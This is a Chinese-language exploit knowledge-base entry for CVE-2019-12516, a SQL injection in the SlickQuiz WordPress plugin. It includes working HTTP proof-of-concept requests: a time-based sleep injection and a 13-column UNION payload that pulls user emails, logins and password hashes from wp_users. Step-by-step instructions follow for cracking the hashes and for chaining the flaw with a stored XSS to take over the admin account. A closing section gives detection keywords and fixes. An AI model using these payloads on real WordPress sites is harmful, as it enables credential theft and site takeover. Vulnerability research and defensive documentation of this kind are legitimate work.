---
id: web-generic-sqli-wordpress-slickquiz-get-quiz-by-id
title: SlickQuiz get_quiz_by_id 把 GET id 直接拼进 SQL：后台 UNION 注入拖 wp_users 邮箱/登录名/密码哈希
type: scenario
domain: web
path: web/generic/sqli
technique: wordpress-plugin-id-raw-sqli-union-wp-users
tags:
- web
- sqli
- wordpress
- plugin
- union
- cve-2019-12516
cve:
- CVE-2019-12516
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1267
  verified_at: '2026-12-14T19:31:55+08:00'
  notes: 已对照原文核对get_quiz_by_id直拼id、13列UNION与h2回显；原文仅在1.3.7.1上验证、未给受影响区间，affected_versions已clear；CVE-2019-12516与原文一致
url: /docs/web/generic/sqli/web-generic-sqli-wordpress-slickquiz-get-quiz-by-id/
draft: false
kb_aliases:
- CVE-2019-12516
- SlickQuiz SQL 注入
- slickquiz-scores id 注入
- WordPress 插件 id 参数注入
---

## 一句话结论

SlickQuiz 的 `slickquiz-scores`/`slickquiz-edit`/`slickquiz-preview` 后台页面把 GET 参数 `id` 原样传给 `get_quiz_by_id()`，后者用 `$wpdb->get_row("SELECT * FROM ... WHERE id = $id")` 直接拼接执行，具备后台会话的攻击者可用时间盲注或 UNION 注入读取 `wp_users` 的邮箱、登录名与密码哈希。

## 原理

- `php/slickquiz-scores.php` 构造方法中执行 `$quiz = $this->get_quiz_by_id( $_GET['id'] );`，`php/slickquiz-model.php` 的 `get_quiz_by_id()` 把 `$id` 直接插入 SQL：`SELECT * FROM $wpdb->prefix . 'plugin_slickquiz' WHERE id = $id`。
- 未做 `intval()`/`absint()`/`$wpdb->prepare()`，`(select*from(select(sleep(5)))a)` 这类子查询可直接作为 `id` 值执行，形成时间盲注。
- 查询结果中的 quiz 名称会回显在页面 `<h2>SlickQuiz Scores for "..."</h2>` 中，因此 UNION 注入可把任意查询结果带入该列回显，直接读出数据，无需逐字符盲注。
- UNION 需要匹配原查询列数（该表查询为 13 列），用 `NULL` 填充其余列，把 `CONCAT(user_email,0x3B,user_login,0x3B,user_pass)` 放在回显列即可。
- 该注入需要 `admin.php` 后台会话；常与同插件的未授权存储型 XSS 串联，由管理员浏览器代发请求。

## 触发条件

- 目标 WordPress 安装并启用 SlickQuiz 插件（原文在 1.3.7.1 上验证；原文未给出明确的受影响版本区间）。
- 攻击者持有可访问 `wp-admin/admin.php?page=slickquiz-*` 的会话（或借 XSS 在管理员浏览器中执行）。
- 数据库用户有权限读取 `wp_users`（WordPress 默认同库同账号，成立）。

## 利用步骤

1. 确认插件存在：访问 `/wp-admin/admin.php?page=slickquiz-scores`，或前台测验页含 `slickquiz` 资源。
2. 时间盲注验证：请求 `?page=slickquiz-scores&id=(select*from(select(sleep(5)))a)`，观察响应延迟约 5 秒。
3. 探列数：`id=1337 ORDER BY n-- -` 逐步递增，或直接按 13 列构造 UNION。
4. UNION 取数：把 `CONCAT(user_email,0x3B,user_login,0x3B,user_pass)` 放进回显列，`FROM wordpress.wp_users`（库名按实际调整），从 `<h2>` 中读取结果。
5. 离线破解 `user_pass` 哈希（WordPress phpass `$P$` 格式）或用哈希登录/改密接管管理员。

## PoC

时间盲注：

```http
GET /wordpress/wp-admin/admin.php?page=slickquiz-scores&id=(select*from(select(sleep(5)))a) HTTP/1.1
Host: victim.example
Cookie: wordpress_logged_in_...=<管理员会话>
```

UNION 拖 `wp_users`：

```http
GET /wordpress/wp-admin/admin.php?page=slickquiz-scores&id=1337%20UNION%20ALL%20SELECT%20NULL,CONCAT(IFNULL(CAST(user_email%20AS%20CHAR),0x20),0x3B,IFNULL(CAST(user_login%20AS%20CHAR),0x20),0x3B,IFNULL(CAST(user_pass%20AS%20CHAR),0x20)),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL%20FROM%20wordpress.wp_users--%20- HTTP/1.1
Host: victim.example
Cookie: wordpress_logged_in_...=<管理员会话>
```

响应中 `<h2>SlickQuiz Scores for "email;login;hash"</h2>` 即为拖出的凭据。

## 变体与关联

- 关联：[[web-generic-xss-wordpress-slickquiz-save-score-unauth-stored]]（同插件未授权存储型 XSS，可在管理员浏览器中同源发起本注入，把认证后注入升级为未授权接管链）。
- 变体：`slickquiz-edit`、`slickquiz-preview` 页面的 `id` 参数同样可达；也可用报错注入或布尔盲注替代 UNION。
- 变体：同类「后台插件页 GET id 直拼」的 WordPress 插件注入，可套用相同 13 列 UNION / 时间盲注流程。
- 边界：插件改用 `$wpdb->prepare()`/`intval()`，或攻击者无后台会话且无可利用的 XSS 时，注入不可达。

## 检测与防御

- 检测：`admin.php?page=slickquiz-*` 请求的 `id` 含括号、`sleep`、`union`、注释符等 SQL 特征；响应时间异常；后台页面出现 `email;login;hash` 形态字符串。
- 防御：`$id` 强制 `intval()`/`absint()` 或使用 `$wpdb->prepare()` 参数化；后台页面加 capability 校验；升级/移除 SlickQuiz 插件。
- 加固：数据库账号最小权限；管理员密码哈希使用强口令并定期轮换；WAF 拦截后台参数中的 SQL 关键字。
